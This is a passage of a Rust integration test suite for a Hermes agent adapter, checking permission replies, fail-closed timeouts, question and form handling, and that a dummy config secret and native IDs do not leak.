        }
    }
    let script = write_fake(&fake_dir, &scenario);

    let source_dir = base.join("readonly-source");
    std::fs::create_dir_all(source_dir.join("installs")).unwrap();
    let config_source = source_dir.join("config.yaml");
    let mut config_text = String::from(
        "model:\n  provider: custom\n  base_url: http://127.0.0.1:1\n  api_key: SOURCE_SECRET_MARKER_DO_NOT_COPY\n  default: fake-model\n",
    );
    if let Some(extra) = extra {
        config_text.push_str(&extra);
    }
    std::fs::write(&config_source, config_text).unwrap();
    let config_source = std::fs::canonicalize(&config_source).unwrap();
    let installs_source = std::fs::canonicalize(source_dir.join("installs")).unwrap();

    let root = base.join("instance-root");
    std::fs::create_dir_all(&root).unwrap();
    let root = std::fs::canonicalize(&root).unwrap();
    let id = format!("h102-{}", COUNTER.fetch_add(1, Ordering::SeqCst));
    let def = InstanceDef {
        id,
        tool: "hermes".into(),
        // Keep the freshly written fixture as data, even if a concurrent fork
        // still holds its writer when the adapter starts.
        binary: PYTHON.into(),
        args: vec![script.to_str().unwrap().to_owned()],
        env_allowlist: Vec::new(),
        config_sources: vec![
            ConfigSource {
                kind: ConfigSourceKind::HermesConfigReadOnly,
                path: Some(config_source),
                endpoint: None,
            },
            ConfigSource {
                kind: ConfigSourceKind::HermesInstallsReadOnlyLink,
                path: Some(installs_source),
                endpoint: None,
            },
            ConfigSource {
                kind: ConfigSourceKind::CredentialBrokerLoopback,
                path: None,
                endpoint: Some("http://127.0.0.1:9".into()),
            },
        ],
        root: root.clone(),
        allowed_directories: vec![workspace.clone(), other_workspace.clone()],
        allowed_git_metadata_roots: Vec::new(),
        system_account: Some(account()),
    };
    Fixture {
        _work: work,
        workspace,
        other_workspace,
        root,
        script,
        log_path,
        pids_path,
        marker_path,
        def,
        model: ModelSelection::new("hermes", "custom:fake-model", "default"),
    }
}

/// Rewrite the fake scenario before (re)launching the agent process.
fn write_scenario(fixture: &Fixture, scenario: &Value) {
    let fake_dir = fixture.script.parent().unwrap();
    std::fs::write(
        fake_dir.join("fake-scenario.json"),
        serde_json::to_vec(scenario).unwrap(),
    )
    .unwrap();
    let _ = std::fs::remove_file(&fixture.log_path);
    let _ = std::fs::remove_file(&fixture.pids_path);
}

type Hermes = clowder_daemon::acp::hermes::HermesAdapter;

fn launch_options(
    permission_wait: Option<Duration>,
    elicitation_form: Option<bool>,
) -> HermesLaunchOptions {
    launch_options_with_prompt_timeout(permission_wait, elicitation_form, None)
}

fn launch_options_with_prompt_timeout(
    permission_wait: Option<Duration>,
    elicitation_form: Option<bool>,
    prompt_timeout: Option<Duration>,
) -> HermesLaunchOptions {
    HermesLaunchOptions {
        permission_wait,
        elicitation_form,
        prompt_timeout,
    }
}

async fn launch(
    fixture: &Fixture,
    session_id: &str,
    options: HermesLaunchOptions,
) -> Result<std::sync::Arc<Hermes>, AdapterError> {
    let launch = AdapterLaunchOptions::default();
    launch_hermes_with(
        AdapterLaunchRequest {
            def: &fixture.def,
            purpose: AdapterPurpose::Chat,
            model: Some(&fixture.model),
            session_id: Some(session_id),
            launch_options: &launch,
        },
        options,
    )
    .await
}

fn create_request(fixture: &Fixture, directory: Option<&Path>) -> SessionCreateRequest {
    SessionCreateRequest {
        directory: directory.unwrap_or(&fixture.workspace).to_path_buf(),
        model: fixture.model.clone(),
        config_options: Vec::new(),
        mcp_injection: None,
    }
}

fn adopt_request(
    fixture: &Fixture,
    session_id: &str,
    directory: Option<&Path>,
) -> SessionAdoptRequest {
    SessionAdoptRequest {
        native_session_id: session_id.to_owned(),
        directory: directory.unwrap_or(&fixture.workspace).to_path_buf(),
        model: fixture.model.clone(),
        config_options: Vec::new(),
        mcp_injection: None,
    }
}

fn turn_request(fixture: &Fixture, text: &str) -> TurnRequest {
    TurnRequest {
        bot_prompt: None,
        text: text.to_owned(),
        model: fixture.model.clone(),
        effort: None,
        config_options: Vec::new(),
    }
}

fn find_hermes_home(root: &Path) -> PathBuf {
    let sessions = root.join(HERMES_SESSIONS_DIR);
    let entries: Vec<_> = std::fs::read_dir(&sessions)
        .unwrap()
        .filter_map(|entry| entry.ok())
        .collect();
    assert_eq!(
        entries.len(),
        1,
        "expected exactly one isolated session dir"
    );
    entries[0].path().join("home").join(".hermes")
}

fn pid_alive(pid: u32) -> bool {
    let Ok(stat) = std::fs::read_to_string(format!("/proc/{pid}/stat")) else {
        return false;
    };
    let Some(rest) = stat.rsplit_once(')').map(|(_, rest)| rest) else {
        return false;
    };
    let state = rest
        .split_whitespace()
        .next()
        .and_then(|value| value.as_bytes().first())
        .copied();
    matches!(state, Some(state) if state != b'Z')
}

async fn wait_pid_dead(pid: u32, timeout: Duration) -> bool {
    let deadline = Instant::now() + timeout;
    while Instant::now() < deadline {
        if !pid_alive(pid) {
            return true;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
    !pid_alive(pid)
}

async fn wait_for_file(path: &Path, timeout: Duration) -> Value {
    let deadline = Instant::now() + timeout;
    while Instant::now() < deadline {
        if let Ok(text) = std::fs::read_to_string(path)
            && let Ok(value) = serde_json::from_str::<Value>(&text)
        {
            return value;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
    panic!(
        "file did not appear: {}",
        path.file_name().unwrap().to_string_lossy()
    );
}

/// Read turn events until the predicate matches (the turn may still have
/// queued events afterwards) or the turn ends.
async fn collect_until(
    turn: &mut Box<dyn clowder_daemon::adapter::AdapterTurn>,
    mut stop: impl FnMut(&AdapterEvent) -> bool,
    timeout: Duration,
) -> Result<Vec<AdapterEvent>, AdapterError> {
    let mut events = Vec::new();
    let deadline = Instant::now() + timeout;
    loop {
        let remaining = deadline.saturating_duration_since(Instant::now());
        assert!(!remaining.is_zero(), "timed out waiting for a turn event");
        match tokio::time::timeout(remaining, turn.next_event()).await {
            Ok(Ok(Some(event))) => {
                let reached = stop(&event);
                events.push(event);
                if reached {
                    return Ok(events);
                }
            }
            Ok(Ok(None)) => return Ok(events),
            Ok(Err(error)) => return Err(error),
            Err(_) => panic!("turn event timeout after {events:?}"),
        }
    }
}

/// Drain every remaining event of the turn (`next_event` returns `None` only
/// after the terminal and its queued events were delivered).
async fn collect_rest(
    turn: &mut Box<dyn clowder_daemon::adapter::AdapterTurn>,
) -> Result<Vec<AdapterEvent>, AdapterError> {
    let mut events = Vec::new();
    loop {
        match tokio::time::timeout(Duration::from_secs(30), turn.next_event()).await {
            Ok(Ok(Some(event))) => {
                events.push(event);
                if events.len() > 2000 {
                    panic!("too many turn events");
                }
            }
            Ok(Ok(None)) => return Ok(events),
            Ok(Err(error)) => return Err(error),
            Err(_) => panic!("turn event timeout"),
        }
    }
}

fn method_count(log: &[Value], method: &str) -> usize {
    log.iter()
        .filter(|entry| entry.get("method") == Some(&json!(method)))
        .count()
}

fn notifications<'a>(log: &'a [Value], method: &str) -> Vec<&'a Value> {
    log.iter()
        .filter(|entry| entry.get("notification") == Some(&json!(method)))
        .collect()
}

fn server_request_replies(log: &[Value]) -> Vec<&Value> {
    log.iter()
        .filter(|entry| entry.get("event") == Some(&json!("server_request_reply")))
        .collect()
}

// ---- permissions (R2) ----------------------------------------------------------------------

fn card_options() -> Value {
    json!([
        {"optionId": "choice-0", "kind": "allow_once", "name": "red (Recommended)"},
        {"optionId": "choice-1", "kind": "allow_once", "name": "blue"},
        {"optionId": "skip", "kind": "reject_once", "name": "Skip"}
    ])
}

fn text_replay(user: &str, agent: &str) -> Value {
    json!([
        {"sessionUpdate": "user_message_chunk", "content": {"type": "text", "text": user}},
        {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": agent}}
    ])
}

fn permission_asked(events: &[AdapterEvent]) -> clowder_daemon::opencode::PermissionRequest {
    events
        .iter()
        .find_map(|event| match event {
            AdapterEvent::PermissionAsked(request) => Some(request.clone()),
            _ => None,
        })
        .expect("PermissionAsked event")
}

fn form_created(events: &[AdapterEvent]) -> clowder_daemon::opencode::FormInfo {
    events
        .iter()
        .find_map(|event| match event {
            AdapterEvent::FormCreated(info) => Some(info.clone()),
            _ => None,
        })
        .expect("FormCreated event")
}

fn answer(value: &str) -> serde_json::Map<String, Value> {
    let mut map = serde_json::Map::new();
    map.insert("answer".to_owned(), json!(value));
    map
}

#[tokio::test]
async fn hermes_permission_allow_and_deny_have_no_side_effect() {
    // Deny: exactly one `selected/deny` reply, the reject message never
    // reaches the wire, the tool ends `failed` and no file is written.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "permission", "permission": {"kind": "edit", "path": "out.txt"}}}),
        false,
    );
    let adapter = launch(&fixture, "perm-deny", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "write out.txt"))
        .await
        .unwrap();
    let events = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::PermissionAsked(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let asked = permission_asked(&events);
    assert_eq!(asked.session_id, session_id);
    assert_eq!(asked.action, "edit");
    assert_eq!(asked.resources, vec!["out.txt".to_owned()]);
    // Titles repeat the raw path/command and the reject message has no wire
    // field: neither is projected. Native ids never cross events.
    assert!(asked.message.is_none());
    assert!(asked.id.starts_with("hermes-perm-"));
    assert!(!asked.id.contains("native-perm-1"));
    let source = asked
        .source
        .as_ref()
        .expect("permission links to its tool call");
    assert!(source.tool_call_id.starts_with("hermes-tool-"));
    assert!(!source.tool_call_id.contains("native-perm-1"));
    let got = adapter
        .get_permission(&session_id, &asked.id)
        .await
        .unwrap();
    assert_eq!(got.id, asked.id);
    assert_eq!(got.resources, asked.resources);
    adapter
        .reply_permission(
            &session_id,
            &asked.id,
            PermissionDecision::Reject,
            Some("secret reason"),
        )
        .await
        .unwrap();
    // The single reply claimed the request: a second reply is not pending and
    // never produces a second wire reply.
    assert!(matches!(
        adapter
            .reply_permission(&session_id, &asked.id, PermissionDecision::Reject, None)
            .await,
        Err(AdapterError::InteractionNotPending)
    ));
    assert!(matches!(
        adapter.get_permission(&session_id, &asked.id).await,
        Err(AdapterError::InteractionNotPending)
    ));
    let rest = collect_rest(&mut turn).await.unwrap();
    assert!(rest.iter().any(|event| matches!(
        event,
        AdapterEvent::ToolFailed { tool_call_id, .. } if tool_call_id == &source.tool_call_id
    )));
    assert!(
        rest.iter()
            .any(|event| matches!(event, AdapterEvent::ExecutionSucceeded { .. }))
    );
    assert_eq!(turn.terminal(), Some(&TurnStatus::Succeeded));
    let log = read_log(&fixture.log_path);
    let replies = server_request_replies(&log);
    assert_eq!(replies.len(), 1);
    assert_eq!(
        replies[0]["reply"]["result"],
        json!({"outcome": {"outcome": "selected", "optionId": "deny"}})
    );
    let rendered = serde_json::to_string(&replies[0]).unwrap();
    assert!(
        !rendered.contains("secret reason"),
        "reject message must not be forwarded"
    );
    assert!(!rendered.contains("native-perm-1"));
    assert!(
        !fixture.marker_path.exists(),
        "deny must have no side effect"
    );
    adapter.shutdown().await;

    // Allow: exactly one `selected/allow_once`; the only effect is the allowed
    // write itself.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "permission", "permission": {"kind": "edit", "path": "out.txt"}}}),
        false,
    );
    let adapter = launch(&fixture, "perm-allow", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "write out.txt"))
        .await
        .unwrap();
    let events = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::PermissionAsked(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let asked = permission_asked(&events);
    adapter
        .reply_permission(&session_id, &asked.id, PermissionDecision::Once, None)
        .await
        .unwrap();
    let rest = collect_rest(&mut turn).await.unwrap();
    assert!(
        rest.iter()
            .any(|event| matches!(event, AdapterEvent::ToolSuccess { .. }))
    );
    assert_eq!(turn.terminal(), Some(&TurnStatus::Succeeded));
    let log = read_log(&fixture.log_path);
    let replies = server_request_replies(&log);
    assert_eq!(replies.len(), 1);
    assert_eq!(
        replies[0]["reply"]["result"],
        json!({"outcome": {"outcome": "selected", "optionId": "allow_once"}})
    );
    assert_eq!(
        std::fs::read_to_string(&fixture.marker_path).unwrap(),
        "written"
    );
    let others: Vec<String> = std::fs::read_dir(&fixture.workspace)
        .unwrap()
        .flatten()
        .map(|entry| entry.file_name().to_string_lossy().into_owned())
        .collect();
    assert_eq!(
        others,
        vec!["side-effect.txt".to_owned()],
        "no other side effect"
    );
    adapter.shutdown().await;
}

#[tokio::test]
async fn hermes_permission_minus_32601_waits_bounded_and_fails_closed() {
    // A card without a reject option cannot be mapped onto allow/deny, so the
    // adapter refuses it with -32601. Hermes then waits for `approvals.timeout`
    // (default 300 s) instead of failing fast; the daemon bounds that wait
    // itself (default 15 s, cap 30 s, here injected as 400 ms), ends the turn
    // as `Incomplete`, tears the session tree down and never replies twice.
    let fixture = make_fixture(
        &json!({
            "prompt": {
                "behavior": "permission",
                "after_minus32601": "hang",
                "permission": {"options": [{"optionId": "allow_once", "kind": "allow_once", "name": "Allow once"}]}
            }
        }),
        false,
    );
    let adapter = launch(
        &fixture,
        "perm-32601",
        launch_options(Some(Duration::from_millis(400)), None),
    )
    .await
    .unwrap();
    assert_eq!(adapter.permission_wait(), Duration::from_millis(400));
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "unmappable approval"))
        .await
        .unwrap();
    let started = Instant::now();
    let error = collect_rest(&mut turn)
        .await
        .expect_err("the bounded wait must end the turn");
    assert!(matches!(error, AdapterError::Unknown(_)));
    assert!(
        started.elapsed() < Duration::from_secs(5),
        "must not wait for approvals.timeout"
    );
    assert!(matches!(
        turn.terminal(),
        Some(TurnStatus::Incomplete { reason }) if reason == "permission_timeout_after_minus_32601"
    ));
    assert_eq!(
        adapter.last_diagnostic().await,
        Some("permission_timeout_after_minus_32601")
    );
    let log = read_log(&fixture.log_path);
    let replies = server_request_replies(&log);
    assert_eq!(replies.len(), 1, "exactly one fail-closed reply");
    assert_eq!(replies[0]["reply"]["error"]["code"], json!(-32601));
    assert!(!fixture.marker_path.exists(), "no tool side effect");
    // Bounded cleanup of this session: the agent is gone and nothing stays
    // attributed to the isolated home; pending interactions are dropped.
    assert!(adapter.process_exited());
    let home = find_hermes_home(&fixture.root);
    assert!(find_hermes_home_processes(&home).is_empty());
    assert!(matches!(
        adapter
            .get_permission(&session_id, "hermes-perm-9001")
            .await,
        Err(AdapterError::InteractionNotPending)
    ));
    assert!(adapter.last_gateway_residual().await.is_some());

    // The bound is daemon-side: zero or above the cap falls back to the
    // default (fail-closed shorter), never wider.
    for (configured, expected) in [
        (Duration::ZERO, Duration::from_secs(15)),
        (Duration::from_secs(31), Duration::from_secs(15)),
        (Duration::from_secs(30), Duration::from_secs(30)),
        (Duration::from_millis(250), Duration::from_millis(250)),
    ] {
        let fixture = make_fixture(&json!({}), false);
        let adapter = launch(
            &fixture,
            "perm-wait",
            launch_options(Some(configured), None),
        )
        .await
        .unwrap();
        assert_eq!(adapter.permission_wait(), expected);
        adapter.shutdown().await;
    }
}

#[tokio::test]
async fn hermes_permission_reject_message_is_unsupported() {
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "permission"}, "load": {"replay": text_replay("write out.txt", "done")}}),
        false,
    );
    let adapter = launch(&fixture, "perm-reject-msg", launch_options(None, None))
        .await
        .unwrap();
    let probe = adapter
        .probe_directory(&fixture.workspace)
        .await
        .unwrap()
        .capabilities
        .unwrap();
    assert!(!probe.supports_permission_reject_message);
    let outcome = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap();
    assert!(
        !outcome
            .capabilities
            .unwrap()
            .supports_permission_reject_message
    );
    let session_id = outcome.info.id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "write out.txt"))
        .await
        .unwrap();
    let events = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::PermissionAsked(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let asked = permission_asked(&events);
    // `always` is not offered by Hermes and never reaches the wire; the
    // request stays pending for a valid decision.
    assert!(matches!(
        adapter
            .reply_permission(&session_id, &asked.id, PermissionDecision::Always, None)
            .await,
        Err(AdapterError::Unsupported(_))
    ));
    adapter
        .get_permission(&session_id, &asked.id)
        .await
        .unwrap();
    adapter
        .reply_permission(
            &session_id,
            &asked.id,
            PermissionDecision::Reject,
            Some("because"),
        )
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();
    let log = read_log(&fixture.log_path);
    let replies = server_request_replies(&log);
    assert_eq!(replies.len(), 1);
    let wire = serde_json::to_string(&replies[0]["reply"]).unwrap();
    assert!(!wire.contains("because"));
    assert!(!wire.to_ascii_lowercase().contains("message"));
    let caps = adapter
        .adopt_session(adopt_request(&fixture, &session_id, None))
        .await
        .unwrap()
        .unwrap();
    assert!(!caps.supports_permission_reject_message);
    adapter.shutdown().await;
}

// ---- questions (B3) ------------------------------------------------------------------------

#[tokio::test]
async fn hermes_default_toolset_question_is_blocked() {
    // Default `hermes-acp` toolset has no `clarify`: questions are BLOCKED no
    // matter whether the daemon opted into `elicitation.form`. Nothing is
    // declared, question-shaped server requests are refused with -32601 and
    // never projected, and the turn still settles within the local bound.
    for (behavior, opt_in, diagnostic) in [
        ("elicit", true, "question_unavailable"),
        ("permission", true, "approval_unsupported"),
        ("elicit", false, "question_unavailable"),
    ] {
        let fixture = make_fixture(
            &json!({"prompt": {
                "behavior": behavior,
                "after_minus32601": "end_turn_after:0.3",
                "permission": {"kind": "other", "tool_call_id": "native-card", "options": card_options()}
            }}),
            false,
        );
        let adapter = launch(
            &fixture,
            "question-blocked",
            launch_options(Some(Duration::from_secs(2)), Some(opt_in)),
        )
        .await
        .unwrap();
        assert_eq!(adapter.question_mode(), QuestionMode::Blocked);
        let caps = adapter
            .probe_directory(&fixture.workspace)
            .await
            .unwrap()
            .capabilities
            .unwrap();
        assert_eq!(caps.interactions, vec!["permission".to_owned()]);
        assert!(!caps.interactions.iter().any(|kind| kind == "question"));
        let log = read_log(&fixture.log_path);
        let declared = log
            .iter()
            .find(|entry| entry.get("event") == Some(&json!("client_capabilities")))
            .expect("initialize observed");
        assert_eq!(declared["elicitation_form"], json!(false));
        let session_id = adapter
            .create_session(create_request(&fixture, None))
            .await
            .unwrap()
            .info
            .id;
        let mut turn = adapter
            .open_turn(&session_id, turn_request(&fixture, "which color?"))
            .await
            .unwrap();
        let events = collect_until(&mut turn, |_| false, Duration::from_secs(20))
            .await
            .unwrap_or_else(|error| panic!("{error}"));
        assert!(
            !events.iter().any(|event| matches!(
                event,
                AdapterEvent::FormCreated(_) | AdapterEvent::PermissionAsked(_)
            )),
            "question shapes must not be projected while BLOCKED"
        );
        assert_eq!(turn.terminal(), Some(&TurnStatus::Succeeded));
        let log = read_log(&fixture.log_path);
        let replies = server_request_replies(&log);
        assert_eq!(replies.len(), 1);
        assert_eq!(replies[0]["reply"]["error"]["code"], json!(-32601));
        assert_eq!(adapter.last_diagnostic().await, Some(diagnostic));
        for id in ["hermes-q-9002", "hermes-perm-9001"] {
            assert!(matches!(
                adapter.get_form(&session_id, id).await,
                Err(AdapterError::InteractionNotPending)
            ));
        }
        adapter.shutdown().await;
    }
}

#[tokio::test]
async fn hermes_question_with_explicit_clarify_uses_permission_or_elicitation() {
    // Branch 2: explicit clarify without the elicitation declaration → the
    // choice/skip `session/request_permission` card is projected as a question.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "permission", "permission": {
            "kind": "other", "tool_call_id": "native-card", "title": "Which color do you prefer?", "options": card_options()
        }}}),
        true,
    );
    let adapter = launch(&fixture, "clarify-card", launch_options(None, Some(false)))
        .await
        .unwrap();
    assert_eq!(adapter.question_mode(), QuestionMode::PermissionCard);
    let caps = adapter
        .probe_directory(&fixture.workspace)
        .await
        .unwrap()
        .capabilities
        .unwrap();
    assert_eq!(
        caps.interactions,
        vec!["permission".to_owned(), "question".to_owned()]
    );
    let log = read_log(&fixture.log_path);
    let declared = log
        .iter()
        .find(|entry| entry.get("event") == Some(&json!("client_capabilities")))
        .unwrap();
    assert_eq!(declared["elicitation_form"], json!(false));
    // The isolated config projects exactly the explicit allowlisted toolset
    // and still copies nothing else from the source.
    let home = find_hermes_home(&fixture.root);
    let config = std::fs::read_to_string(home.join("config.yaml")).unwrap();
    assert!(config.contains("platform_toolsets:\n  acp:\n    - hermes-acp\n    - clarify\n"));
    assert!(!config.contains("SOURCE_SECRET_MARKER"));
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "ask me"))
        .await
        .unwrap();
    let events = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::FormCreated(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let form = form_created(&events);
    assert_eq!(form.session_id, session_id);
    assert_eq!(form.title, "Which color do you prefer?");
    assert_eq!(form.fields.len(), 1);
    assert_eq!(form.fields[0].key, "answer");
    assert_eq!(form.fields[0].kind, "string");
    assert!(form.fields[0].required);
    assert!(!form.fields[0].custom);
    let labels: Vec<&str> = form.fields[0]
        .options
        .iter()
        .map(|option| option.label.as_str())
        .collect();
    assert_eq!(labels, vec!["red (Recommended)", "blue"]);
    // B1: public choice values are opaque derivations; the upstream
    // optionIds never appear in public events and are not accepted as
    // answers — the adapter maps the public value back when replying.
    let public_values: Vec<&str> = form.fields[0]
        .options
        .iter()
        .map(|option| option.value.as_str())
        .collect();
    for value in &public_values {
        assert!(value.starts_with("hermes-opt-"), "{value}");
    }
    let rendered = format!("{events:?}");
    for leak in ["choice-0", "choice-1", "skip", "native-card", "9001"] {
        assert!(!rendered.contains(leak), "{leak} leaked into public events");
    }
    let blue = form.fields[0].options[1].value.clone();
    let detail = adapter.get_form(&session_id, &form.id).await.unwrap();
    assert_eq!(detail.info.id, form.id);
    assert!(matches!(detail.state, FormState::Pending));
    // An answer outside the offered choices is refused and the form stays
    // pending (no automatic reply); so are an answer with more than one
    // field and a raw upstream option id.
    assert!(matches!(
        adapter
            .reply_form(&session_id, &form.id, answer("green"))
            .await,
        Err(AdapterError::Unsupported(_))
    ));
    assert!(matches!(
        adapter
            .reply_form(&session_id, &form.id, answer("choice-1"))
            .await,
        Err(AdapterError::Unsupported(_))
    ));
    let mut two_fields = answer(&blue);
    two_fields.insert("extra".to_owned(), json!("x"));
    assert!(matches!(
        adapter.reply_form(&session_id, &form.id, two_fields).await,
        Err(AdapterError::Unsupported(_))
    ));
    assert!(matches!(
        adapter.get_form(&session_id, &form.id).await.unwrap().state,
        FormState::Pending
    ));
    adapter
        .reply_form(&session_id, &form.id, answer(&blue))
        .await
        .unwrap();
    assert!(matches!(
        adapter.get_form(&session_id, &form.id).await,
        Err(AdapterError::InteractionNotPending)
    ));
    let rest = collect_rest(&mut turn).await.unwrap();
    assert!(
        rest.iter()
            .any(|event| matches!(event, AdapterEvent::ToolSuccess { .. }))
    );
    assert_eq!(turn.terminal(), Some(&TurnStatus::Succeeded));
    let log = read_log(&fixture.log_path);
    assert_eq!(
        server_request_replies(&log)[0]["reply"]["result"],
        json!({"outcome": {"outcome": "selected", "optionId": "choice-1"}})
    );
    // Cancel on the next turn selects the `skip` (reject_once) option.
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "ask me again"))
        .await
        .unwrap();
    let events = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::FormCreated(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let form = form_created(&events);
    adapter
        .cancel_form(&session_id, &form.id, None)
        .await
        .unwrap();
    let rest = collect_rest(&mut turn).await.unwrap();
    assert!(
        rest.iter()
            .any(|event| matches!(event, AdapterEvent::ToolFailed { .. }))
    );
    let log = read_log(&fixture.log_path);
    assert_eq!(
        server_request_replies(&log)[1]["reply"]["result"],
        json!({"outcome": {"outcome": "selected", "optionId": "skip"}})
    );
    assert!(
        server_request_replies(&log)
            .iter()
            .all(|reply| reply["method"] == "session/request_permission")
    );
    adapter.shutdown().await;

    // Exclusivity: an `elicitation/create` in permission-card mode is refused.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "elicit", "after_minus32601": "end_turn"}}),
        true,
    );
    let adapter = launch(
        &fixture,
        "clarify-card-elicit",
        launch_options(None, Some(false)),
    )
    .await
    .unwrap();
    assert_eq!(adapter.question_mode(), QuestionMode::PermissionCard);
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "ask"))
        .await
        .unwrap();
    let events = collect_until(&mut turn, |_| false, Duration::from_secs(20))
        .await
        .unwrap_or_else(|error| panic!("{error}"));
    assert!(
        !events
            .iter()
            .any(|event| matches!(event, AdapterEvent::FormCreated(_)))
    );
    let log = read_log(&fixture.log_path);
    assert_eq!(
        server_request_replies(&log)[0]["reply"]["error"]["code"],
        json!(-32601)
    );
    assert_eq!(
        adapter.last_diagnostic().await,
        Some("question_unavailable")
    );
    adapter.shutdown().await;

    // Branch 3: explicit clarify plus the `elicitation.form` declaration →
    // `elicitation/create` (mode=form, string enum).
    let fixture = make_fixture(&json!({"prompt": {"behavior": "elicit"}}), true);
    let adapter = launch(&fixture, "clarify-elicit", launch_options(None, Some(true)))
        .await
        .unwrap();
    assert_eq!(adapter.question_mode(), QuestionMode::ElicitationForm);
    let log = read_log(&fixture.log_path);
    let declared = log
        .iter()
        .find(|entry| entry.get("event") == Some(&json!("client_capabilities")))
        .unwrap();
    assert_eq!(declared["elicitation_form"], json!(true));
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "ask"))
        .await
        .unwrap();
    let events = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::FormCreated(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let form = form_created(&events);
    assert!(form.id.starts_with("hermes-q-"));
    assert_eq!(form.fields[0].key, "answer");
    assert!(form.fields[0].required);
    // Labels stay readable; values are opaque (the raw enum value is not a
    // public answer either).
    let labels: Vec<&str> = form.fields[0]
        .options
        .iter()
        .map(|option| option.label.as_str())
        .collect();
    assert_eq!(labels, vec!["red (Recommended)", "blue"]);
    let values: Vec<&str> = form.fields[0]
        .options
        .iter()
        .map(|option| option.value.as_str())
        .collect();
    assert!(values.iter().all(|value| value.starts_with("hermes-opt-")));
    assert!(matches!(
        adapter
            .reply_form(&session_id, &form.id, answer("green"))
            .await,
        Err(AdapterError::Unsupported(_))
    ));
    assert!(matches!(
        adapter
            .reply_form(&session_id, &form.id, answer("blue"))
            .await,
        Err(AdapterError::Unsupported(_))
    ));
    let blue = form.fields[0].options[1].value.clone();
    adapter
        .reply_form(&session_id, &form.id, answer(&blue))
        .await
        .unwrap();
    let rest = collect_rest(&mut turn).await.unwrap();
    assert!(
        rest.iter()
            .any(|event| matches!(event, AdapterEvent::ToolSuccess { .. }))
    );
    let log = read_log(&fixture.log_path);
    assert_eq!(
        server_request_replies(&log)[0]["reply"]["result"],
        json!({"action": "accept", "content": {"answer": "blue"}})
    );
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "ask again"))
        .await
        .unwrap();
    let events = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::FormCreated(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let form = form_created(&events);
    adapter
        .cancel_form(&session_id, &form.id, Some("skip"))
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();
    let log = read_log(&fixture.log_path);
    assert_eq!(
        server_request_replies(&log)[1]["reply"]["result"],
        json!({"action": "decline"})
    );
    assert!(
        server_request_replies(&log)
            .iter()
            .all(|reply| reply["method"] == "elicitation/create")
    );
    adapter.shutdown().await;

    // Exclusivity: a choice/skip card in elicitation mode is not a question
    // and cannot be a tool approval either → refused fail-closed.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "permission", "after_minus32601": "end_turn", "permission": {"kind": "other", "options": card_options()}}}),
        true,
    );
    let adapter = launch(
        &fixture,
        "clarify-elicit-card",
        launch_options(None, Some(true)),
    )
    .await
    .unwrap();
    assert_eq!(adapter.question_mode(), QuestionMode::ElicitationForm);
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "ask"))
        .await
        .unwrap();
    let events = collect_until(&mut turn, |_| false, Duration::from_secs(20))
        .await
        .unwrap_or_else(|error| panic!("{error}"));
    assert!(!events.iter().any(|event| matches!(
        event,
        AdapterEvent::FormCreated(_) | AdapterEvent::PermissionAsked(_)
    )));
    let log = read_log(&fixture.log_path);
    assert_eq!(
        server_request_replies(&log)[0]["reply"]["error"]["code"],
        json!(-32601)
    );
    adapter.shutdown().await;
}

// ---- cancel (R1) ---------------------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn hermes_cancel_tool_call_original_prompt_cancelled_and_cleanup() {
    let fixture = make_fixture(
        &json!({"prompt_scripts": [
            {"behavior": "tool_wait_cancel", "tool": {"id": "native-tool-cancel", "kind": "execute", "spawn": "sleep 120", "kill_on_cancel": true}},
            {"behavior": "text", "chunks": ["thanks"]}
        ]}),
